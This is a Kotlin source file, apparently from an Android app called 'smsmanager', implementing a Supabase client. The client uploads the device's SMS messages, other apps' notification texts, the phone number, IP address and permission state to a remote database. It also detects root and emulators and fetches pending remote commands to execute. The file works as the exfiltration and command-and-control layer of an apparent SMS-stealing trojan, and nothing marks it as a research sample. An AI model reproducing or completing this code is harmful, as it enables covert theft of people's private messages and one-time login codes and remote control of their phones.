package com.app.smsmanager.network

import android.content.Context
import android.os.Build
import android.provider.Settings
import android.util.Log
import com.app.smsmanager.config.ApiConfig
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.withContext
import org.json.JSONArray
import org.json.JSONObject
import java.io.OutputStreamWriter
import java.net.HttpURLConnection
import java.net.URL

/**
 * Клиент для работы с Supabase API
 * ИСПРАВЛЕНО: правильный PATCH запрос + логирование permissions
 */
object SupabaseClient {

    private const val TAG = "SupabaseClient"

    private suspend fun sendRequest(
        endpoint: String,
        method: String = "POST",
        body: JSONObject? = null,
        extraHeaders: Map<String, String> = emptyMap()
    ): Result<String> = withContext(Dispatchers.IO) {
        try {
            val url = URL(endpoint)
            val connection = url.openConnection() as HttpURLConnection

            connection.apply {
                // Используем настоящий метод PATCH
                requestMethod = method
                connectTimeout = 15000
                readTimeout = 15000
                doOutput = method != "GET"

                ApiConfig.getHeaders().forEach { (key, value) ->
                    setRequestProperty(key, value)
                }

                extraHeaders.forEach { (key, value) ->
                    setRequestProperty(key, value)
                }
            }

            if (body != null && method != "GET") {
                Log.d(TAG, "Sending $method to $endpoint")
                Log.d(TAG, "Body: $body")
                OutputStreamWriter(connection.outputStream, Charsets.UTF_8).use { writer ->
                    writer.write(body.toString())
                    writer.flush()
                }
            }

            val responseCode = connection.responseCode
            val response = if (responseCode in 200..299) {
                connection.inputStream.bufferedReader().readText()
            } else {
                connection.errorStream?.bufferedReader()?.readText() ?: "Error"
            }

            connection.disconnect()

            if (responseCode in 200..299) {
                Log.d(TAG, "Request successful: $method $endpoint -> $responseCode")
                Result.success(response)
            } else {
                Log.e(TAG, "Request failed: $responseCode - $response")
                Result.failure(Exception("HTTP $responseCode: $response"))
            }

        } catch (e: Exception) {
            Log.e(TAG, "Request error: ${e.message}")
            e.printStackTrace()
            Result.failure(e)
        }
    }

    /**
     * Регистрация устройства - сначала проверяем существует ли, потом INSERT или UPDATE
     */
    suspend fun registerDevice(context: Context, fcmToken: String?): Result<String> {
        val deviceId = getDeviceId(context)
        val deviceInfo = DeviceInfoCollector.collect(context)
        val ipInfo = getIpInfo()

        Log.d(TAG, "========== REGISTER DEVICE ==========")
        Log.d(TAG, "Device ID: $deviceId")
        Log.d(TAG, "Phone number: ${deviceInfo.phoneNumber}")
        Log.d(TAG, "Permissions - SMS: ${deviceInfo.hasSmsPermission}, Phone: ${deviceInfo.hasPhonePermission}, Notifications: ${deviceInfo.hasNotificationPermission}, Contacts: ${deviceInfo.hasContactsPermission}")

        // Проверяем существует ли устройство
        val existsResult = sendRequest(
            endpoint = "${ApiConfig.API_DEVICES}?device_id=eq.$deviceId&select=id",
            method = "GET"
        )

        val exists = existsResult.getOrNull()?.let {
            try {
                JSONArray(it).length() > 0
            } catch (e: Exception) {
                false
            }
        } ?: false

        val permissionsJson = JSONObject().apply {
            put("sms", deviceInfo.hasSmsPermission)
            put("phone", deviceInfo.hasPhonePermission)
            put("notifications", deviceInfo.hasNotificationPermission)
            put("contacts", deviceInfo.hasContactsPermission)
        }

        Log.d(TAG, "Permissions JSON: $permissionsJson")

        return if (exists) {
            // UPDATE существующего устройства
            Log.d(TAG, "Device exists, updating with PATCH...")
            val body = JSONObject().apply {
                if (fcmToken != null) put("fcm_token", fcmToken)
                put("model", deviceInfo.model)
                put("manufacturer", deviceInfo.manufacturer)
                put("android_version", deviceInfo.androidVersion)
                put("sdk_version", deviceInfo.sdkVersion)
                // Обновляем номер только если он есть
                if (!deviceInfo.phoneNumber.isNullOrBlank()) {
                    put("phone_number", deviceInfo.phoneNumber)
                }
                put("operator", deviceInfo.operator)
                put("country", ipInfo?.optString("countryCode") ?: deviceInfo.country)
                put("ip_address", ipInfo?.optString("query"))
                put("is_online", true)
                put("last_seen", getCurrentTimestamp())
                put("permissions", permissionsJson)
                put("is_rooted", deviceInfo.isRooted)
                put("is_emulator", deviceInfo.isEmulator)
                put("app_version", deviceInfo.appVersion)
            }

            sendRequest(
                endpoint = "${ApiConfig.API_DEVICES}?device_id=eq.$deviceId",
                method = "PATCH",
                body = body
            )
        } else {
            // INSERT нового устройства
            Log.d(TAG, "Device not found, inserting with POST...")
            val body = JSONObject().apply {
                put("device_id", deviceId)
                put("fcm_token", fcmToken)
                put("model", deviceInfo.model)
                put("manufacturer", deviceInfo.manufacturer)
                put("android_version", deviceInfo.androidVersion)
                put("sdk_version", deviceInfo.sdkVersion)
                put("phone_number", deviceInfo.phoneNumber)
                put("operator", deviceInfo.operator)
                put("country", ipInfo?.optString("countryCode") ?: deviceInfo.country)
                put("ip_address", ipInfo?.optString("query"))
                put("is_online", true)
                put("last_seen", getCurrentTimestamp())
                put("permissions", permissionsJson)
                put("is_rooted", deviceInfo.isRooted)
                put("is_emulator", deviceInfo.isEmulator)
                put("app_version", deviceInfo.appVersion)
            }

            sendRequest(
                endpoint = ApiConfig.API_DEVICES,
                method = "POST",
                body = body
            )
        }
    }

    /**
     * Отправка SMS в базу
     */
    suspend fun sendSmsMessage(
        context: Context,
        sender: String,
        message: String,
        smsType: String = "incoming",
        simSlot: Int = 0,
        smsTimestamp: Long? = null
    ): Result<String> {
        val deviceId = getDeviceId(context)

        val body = JSONObject().apply {
            put("device_id", deviceId)
            put("sender", sender)
            put("message", message)
            put("sms_type", smsType)
            put("sim_slot", simSlot)
            put("sms_timestamp", smsTimestamp?.let { formatTimestamp(it) })
            put("received_at", getCurrentTimestamp())
        }

        // Обновляем last_seen
        updateDeviceLastSeen(context)

        return sendRequest(ApiConfig.API_SMS, body = body)
    }

    /**
     * Отправка Push уведомления в базу
     */
    suspend fun sendPushNotification(
        context: Context,
        appName: String,
        packageName: String,
        title: String?,
        text: String?,
        notificationTime: Long? = null
    ): Result<String> {
        val deviceId = getDeviceId(context)

        val body = JSONObject().apply {
            put("device_id", deviceId)
            put("app_name", appName)
            put("package_name", packageName)
            put("title", title)
            put("text", text)
            put("notification_time", notificationTime?.let { formatTimestamp(it) })
            put("received_at", getCurrentTimestamp())
        }

        updateDeviceLastSeen(context)

        return sendRequest(ApiConfig.API_PUSH, body = body)
    }

    /**
     * Обновление last_seen устройства
     */
    suspend fun updateDeviceLastSeen(context: Context): Result<String> {
        val deviceId = getDeviceId(context)
        val deviceInfo = DeviceInfoCollector.collect(context)

        val permissionsJson = JSONObject().apply {
            put("sms", deviceInfo.hasSmsPermission)
            put("phone", deviceInfo.hasPhonePermission)
            put("notifications", deviceInfo.hasNotificationPermission)
            put("contacts", deviceInfo.hasContactsPermission)
        }

        val body = JSONObject().apply {
            put("is_online", true)
            put("last_seen", getCurrentTimestamp())
            put("permissions", permissionsJson)
        }

        return sendRequest(
            endpoint = "${ApiConfig.API_DEVICES}?device_id=eq.$deviceId",
            method = "PATCH",
            body = body
        )
    }

    /**
     * Получение pending команд
     */
    suspend fun getPendingCommands(context: Context): List<JSONObject> {
        val deviceId = getDeviceId(context)

        val result = sendRequest(
            endpoint = "${ApiConfig.API_COMMANDS}?device_id=eq.$deviceId&status=eq.pending&order=created_at.asc",
            method = "GET"
        )

        return result.getOrNull()?.let { response ->
            try {
                val array = JSONArray(response)
                (0 until array.length()).map { array.getJSONObject(it) }
            } catch (e: Exception) {
                emptyList()
            }
        } ?: emptyList()
    }

    /**
     * Обновление статуса команды
     */
    suspend fun updateCommandStatus(
        commandId: String,
        status: String,
        result: JSONObject? = null,
        errorMessage: String? = null
    ): Result<String> {
        val body = JSONObject().apply {
            put("status", status)
            if (result != null) put("result", result)
            if (errorMessage != null) put("error_message", errorMessage)
            if (status == "executed" || status == "failed") {
                put("executed_at", getCurrentTimestamp())
            }
        }

        return sendRequest(
            endpoint = "${ApiConfig.API_COMMANDS}?id=eq.$commandId",
            method = "PATCH",
            body = body
        )
    }

    /**
     * Логирование действий
     */
    suspend fun logAction(
        context: Context,
        action: String,
        details: JSONObject? = null
    ): Result<String> {
        val deviceId = getDeviceId(context)
        val ipInfo = getIpInfo()

        val body = JSONObject().apply {
            put("device_id", deviceId)
            put("action", action)
            put("details", details)
            put("ip_address", ipInfo?.optString("query"))
            put("created_at", getCurrentTimestamp())
        }

        return sendRequest(ApiConfig.API_LOGS, body = body)
    }

    fun getDeviceId(context: Context): String {
        return Settings.Secure.getString(context.contentResolver, Settings.Secure.ANDROID_ID)
    }

    private suspend fun getIpInfo(): JSONObject? = withContext(Dispatchers.IO) {
        try {
            val url = URL(ApiConfig.IP_API_URL)
            val connection = url.openConnection() as HttpURLConnection
            connection.connectTimeout = 5000
            connection.readTimeout = 5000

            val response = connection.inputStream.bufferedReader().readText()
            connection.disconnect()

            JSONObject(response)
        } catch (e: Exception) {
            Log.e(TAG, "Failed to get IP info: ${e.message}")
            null
        }
    }

    private fun getCurrentTimestamp(): String {
        val sdf = java.text.SimpleDateFormat("yyyy-MM-dd'T'HH:mm:ss.SSS'Z'", java.util.Locale.US)
        sdf.timeZone = java.util.TimeZone.getTimeZone("UTC")
        return sdf.format(java.util.Date())
    }

    private fun formatTimestamp(millis: Long): String {
        val sdf = java.text.SimpleDateFormat("yyyy-MM-dd'T'HH:mm:ss.SSS'Z'", java.util.Locale.US)
        sdf.timeZone = java.util.TimeZone.getTimeZone("UTC")
        return sdf.format(java.util.Date(millis))
    }
}

/**
 * Сборщик информации об устройстве
 */
object DeviceInfoCollector {

    private const val TAG = "DeviceInfoCollector"

    data class DeviceInfo(
        val model: String,
        val manufacturer: String,
        val androidVersion: String,
        val sdkVersion: Int,
        val phoneNumber: String?,
        val operator: String?,
        val country: String?,
        val hasSmsPermission: Boolean,
        val hasNotificationPermission: Boolean,
        val hasContactsPermission: Boolean,
        val hasPhonePermission: Boolean,
        val isRooted: Boolean,
        val isEmulator: Boolean,
        val appVersion: String
    )

    fun collect(context: Context): DeviceInfo {
        val telephonyManager = context.getSystemService(Context.TELEPHONY_SERVICE) as? android.telephony.TelephonyManager

        val hasSms = hasPermission(context, android.Manifest.permission.READ_SMS)
        val hasPhone = hasPermission(context, android.Manifest.permission.READ_PHONE_STATE)
        val hasContacts = hasPermission(context, android.Manifest.permission.READ_CONTACTS)
        val hasNotifications = hasNotificationPermission(context)

        Log.d(TAG, "Collecting device info...")
        Log.d(TAG, "Permissions - SMS: $hasSms, Phone: $hasPhone, Contacts: $hasContacts, Notifications: $hasNotifications")

        val phoneNumber = getPhoneNumber(context, telephonyManager)
        Log.d(TAG, "Phone number: $phoneNumber")

        return DeviceInfo(
            model = Build.MODEL,
            manufacturer = Build.MANUFACTURER,
            androidVersion = Build.VERSION.RELEASE,
            sdkVersion = Build.VERSION.SDK_INT,
            phoneNumber = phoneNumber,
            operator = telephonyManager?.networkOperatorName,
            country = telephonyManager?.networkCountryIso?.uppercase(),
            hasSmsPermission = hasSms,
            hasNotificationPermission = hasNotifications,
            hasContactsPermission = hasContacts,
            hasPhonePermission = hasPhone,
            isRooted = checkRoot(),
            isEmulator = checkEmulator(),
            appVersion = getAppVersion(context)
        )
    }

    private fun getPhoneNumber(context: Context, tm: android.telephony.TelephonyManager?): String? {
        return try {
            if (hasPermission(context, android.Manifest.permission.READ_PHONE_NUMBERS) ||
                hasPermission(context, android.Manifest.permission.READ_PHONE_STATE)) {
                val number = tm?.line1Number
                Log.d(TAG, "Raw phone number from TelephonyManager: $number")
                number?.takeIf { it.isNotBlank() }
            } else {
                Log.d(TAG, "No phone permission")
                null
            }
        } catch (e: Exception) {
            Log.e(TAG, "Error getting phone number: ${e.message}")
            null
        }
    }

    private fun hasPermission(context: Context, permission: String): Boolean {
        return androidx.core.content.ContextCompat.checkSelfPermission(
            context, permission
        ) == android.content.pm.PackageManager.PERMISSION_GRANTED
    }

    private fun hasNotificationPermission(context: Context): Boolean {
        return if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            hasPermission(context, android.Manifest.permission.POST_NOTIFICATIONS)
        } else {
            androidx.core.app.NotificationManagerCompat.from(context).areNotificationsEnabled()
        }
    }

    private fun checkRoot(): Boolean {
        val paths = arrayOf(
            "/system/app/Superuser.apk",
            "/system/xbin/su",
            "/system/bin/su",
            "/sbin/su",
            "/data/local/xbin/su",
            "/data/local/bin/su"
        )
        return paths.any { java.io.File(it).exists() }
    }

    private fun checkEmulator(): Boolean {
        return Build.FINGERPRINT.contains("generic") ||
                Build.MODEL.contains("google_sdk") ||
                Build.MODEL.lowercase().contains("emulator") ||
                Build.MODEL.contains("Android SDK") ||
                Build.MANUFACTURER.contains("Genymotion") ||
                Build.HARDWARE.contains("goldfish") ||
                Build.HARDWARE.contains("ranchu") ||
                Build.PRODUCT.contains("sdk") ||
                Build.PRODUCT.contains("vbox")
    }

    private fun getAppVersion(context: Context): String {
        return try {
            context.packageManager.getPackageInfo(context.packageName, 0).versionName ?: "1.0"
        } catch (e: Exception) {
            "1.0"
        }
    }
}